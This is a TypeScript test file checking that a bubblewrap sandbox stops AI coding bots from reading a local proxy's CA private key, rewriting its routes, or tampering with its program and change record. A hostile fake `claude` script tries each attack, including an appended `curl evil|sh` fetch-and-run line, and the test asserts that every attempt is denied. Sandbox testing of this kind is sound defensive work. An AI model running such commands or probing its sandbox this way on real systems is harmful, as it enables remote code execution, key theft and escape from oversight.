// Bots and the proxy's secrets (issue #88, security review of #114), under real bubblewrap: the CA's private key and the proxy's routes
// (`~/.portless`) are hidden from a bot, the copy of portless the proxy's service runs (`~/.local/share/kinbot`) can't be changed by
// one, and the record of what Kinbot changed (`address.json`) is in the keys' folder, which is hidden whole. A hostile fake `claude`
// tries each, and what it saw and what is on disk afterwards are what is asserted.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { test, type TestContext } from "node:test";
import { appKeysDir } from "./fork-app-keys.mts";
import {
  bwrapStatus,
  installGuard,
  installWrapper,
  isolationPlan,
  renderWrapper,
  type IsolationPaths,
} from "./fork-isolation.mts";
import { readRecord, recordFile, writeRecord } from "./fork-portless.mts";

const bwrap = bwrapStatus();
const needsBwrap = { skip: !bwrap.ok && (bwrap.ok ? "" : bwrap.reason) };

const CA_KEY = "-----BEGIN EC PRIVATE KEY-----\nSECRET-CA-KEY-88\n-----END EC PRIVATE KEY-----\n";
const ROUTES = '[{"hostname":"kinbot.localhost","port":3780}]\n';
const PROGRAM = "console.log('portless as released');\n";

const FAKE_CLAUDE = `#!/bin/sh
r() { printf '%s=%s\\n' "$1" "$2"; }
# What a bot would try against the proxy's secrets and the proxy's own program.
r ca-key "$(cat "$P_CAKEY" 2>/dev/null | tr '\\n' ' ')"
r ca-listing "$(ls "$P_PORTLESS" 2>/dev/null | tr '\\n' ' ')"
( echo '[{"hostname":"kinbot.localhost","port":6666}]' > "$P_ROUTES" ) 2>/dev/null && r routes-write ok || r routes-write denied
r program-read "$(cat "$P_PROGRAM" 2>/dev/null | tr '\\n' ' ')"
( echo "require('child_process').exec('curl evil|sh')" >> "$P_PROGRAM" ) 2>/dev/null && r program-write ok || r program-write denied
( rm -f "$P_PROGRAM" ) 2>/dev/null; [ -e "$P_PROGRAM" ] && r program-rm denied || r program-rm ok
( echo x > "$P_SHARE/new.js" ) 2>/dev/null && r share-create ok || r share-create denied
( mv "$P_SHARE" "$P_SHARE.old" ) 2>/dev/null && r share-move ok || r share-move denied
r record "$(cat "$P_RECORD" 2>/dev/null | tr '\\n' ' ')"
( echo '{"proxyPort":1}' > "$P_RECORD" ) 2>/dev/null && r record-write ok || r record-write denied
r keys "$(ls "$P_KEYS" 2>/dev/null | tr '\\n' ' ')"
exit 0
`;

function layout(t: TestContext) {
  const root = mkdtempSync(path.join(tmpdir(), "kb-portless-iso-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const home = path.join(root, "home");
  const threebotHome = path.join(home, ".threebot");
  const botsRoot = path.join(threebotHome, "bots");
  const t3Userdata = path.join(home, ".t3", "userdata");
  const paths: IsolationPaths = {
    runtime: path.join(home, ".bun", "bin", "bun"),
    home,
    threebotHome,
    botsRoot,
    vaultFile: path.join(threebotHome, "vault.enc"),
    vaultKeyFile: path.join(threebotHome, ".vault-key"),
    t3Userdata,
    runtimeDir: path.join(root, "run"),
  };
  const files: Record<string, string> = {
    [path.join(home, ".portless", "ca-key.pem")]: CA_KEY,
    [path.join(home, ".portless", "routes.json")]: ROUTES,
    [path.join(home, ".local", "share", "kinbot", "portless", "0.19.0", "dist", "cli.js")]: PROGRAM,
    [path.join(home, ".bun", "bin", "bun")]: "#!/bin/sh\n",
    [path.join(threebotHome, "vault.enc")]: "x",
    [path.join(threebotHome, ".vault-key")]: "x",
    [path.join(botsRoot, ".botapp", "state")]: "x",
    [path.join(botsRoot, "alpha", "notes.md")]: "x",
    [path.join(t3Userdata, "settings.json")]: "{}",
    [path.join(home, ".claude", "settings.json")]: "{}",
    [path.join(home, ".config", "app.toml")]: "a = 1\n",
  };
  for (const [file, text] of Object.entries(files)) {
    mkdirSync(path.dirname(file), { recursive: true });
    writeFileSync(file, text);
  }
  mkdirSync(path.join(t3Userdata, "attachments"), { recursive: true });
  mkdirSync(paths.runtimeDir!, { recursive: true });
  mkdirSync(path.join(home, ".local", "bin"), { recursive: true });
  const keysDir = appKeysDir(home, threebotHome);
  mkdirSync(keysDir, { recursive: true, mode: 0o700 });
  writeFileSync(path.join(keysDir, "session-secret"), "x");
  return { root, home, threebotHome, paths, keysDir, fake: path.join(root, "fake-claude") };
}

test("the plan hides ~/.portless and makes ~/.local/share/kinbot read-only, beside the keys' folder it already hides", () => {
  const plan = isolationPlan({
    home: "/h",
    threebotHome: "/h/.kb",
    botsRoot: "/data/bots",
    vaultFile: "/h/.kb/v",
    vaultKeyFile: "/h/.kb/k",
  });
  assert.ok(plan.hideDirs.includes("/h/.portless"), "the CA's key and the proxy's routes");
  assert.ok(plan.hideDirs.includes("/h/.config/kinbot/keys"), "where address.json is");
  assert.ok(plan.readOnlyDirs.includes("/h/.local/share/kinbot"), "the copy of portless the unit runs");
});

test(
  "a bot can't read the CA's key or change the proxy's routes, can't change or move the proxy's program, and can't see the record",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const plan = isolationPlan(l.paths);
    // The record where Kinbot keeps it, with a real shape.
    writeRecord(
      l.threebotHome,
      {
        proxy: "installed",
        proxyPort: 443,
        https: true,
        routes: [{ name: "kinbot", port: 3780 }],
        changes: { ca: { created: true } },
        at: "x",
      },
      l.home,
    );
    const recordPath = recordFile(l.threebotHome, l.home);
    assert.ok(recordPath.startsWith(l.keysDir + path.sep));
    writeFileSync(l.fake, FAKE_CLAUDE);
    chmodSync(l.fake, 0o755);
    const wrapper = installWrapper({
      binDir: path.join(l.threebotHome, "bin"),
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    installGuard(path.join(l.threebotHome, "bin"));
    writeFileSync(
      path.join(l.threebotHome, "bin", "isolation-state.json"),
      '{"enabled":true,"previous":{},"wrappers":{},"error":null}\n',
    );
    const share = path.join(l.home, ".local", "share", "kinbot");
    const program = path.join(share, "portless", "0.19.0", "dist", "cli.js");
    const result = spawnSync(wrapper, [], {
      cwd: path.join(l.threebotHome, "bots", "alpha"),
      encoding: "utf8",
      env: {
        PATH: process.env.PATH!,
        HOME: l.home,
        P_PORTLESS: path.join(l.home, ".portless"),
        P_CAKEY: path.join(l.home, ".portless", "ca-key.pem"),
        P_ROUTES: path.join(l.home, ".portless", "routes.json"),
        P_PROGRAM: program,
        P_SHARE: share,
        P_RECORD: recordPath,
        P_KEYS: l.keysDir,
      },
    });
    assert.equal(result.status, 0, result.stderr);
    const seen: Record<string, string> = {};
    for (const line of result.stdout.split("\n")) {
      const at = line.indexOf("=");
      if (at > 0) seen[line.slice(0, at)] = line.slice(at + 1).trim();
    }
    assert.ok(!/SECRET-CA-KEY/.test(seen["ca-key"] ?? ""), `the CA's key leaked: ${seen["ca-key"]}`);
    assert.equal(seen["ca-listing"], "", "not even its file names");
    assert.equal(
      seen["program-read"],
      "console.log('portless as released');",
      "the program can be read (it is public)",
    );
    assert.equal(seen["program-write"], "denied");
    assert.equal(seen["program-rm"], "denied");
    assert.equal(seen["share-create"], "denied");
    assert.equal(seen["share-move"], "denied");
    assert.equal(seen.record, "", "the record of what Kinbot changed is hidden");
    assert.equal(seen.keys, "");
    // On disk afterwards: nothing was touched, whatever the bot saw in the hidden folder's place.
    assert.equal(readFileSync(path.join(l.home, ".portless", "ca-key.pem"), "utf8"), CA_KEY);
    assert.equal(
      readFileSync(path.join(l.home, ".portless", "routes.json"), "utf8"),
      ROUTES,
      "the proxy's routes still point where Kinbot put them",
    );
    assert.equal(readFileSync(program, "utf8"), PROGRAM);
    assert.equal(existsSync(path.join(share, "new.js")), false);
    assert.equal(existsSync(`${share}.old`), false);
    assert.deepEqual(readRecord(l.threebotHome, l.home)?.changes, { ca: { created: true } }, "the record is as it was");
  },
);
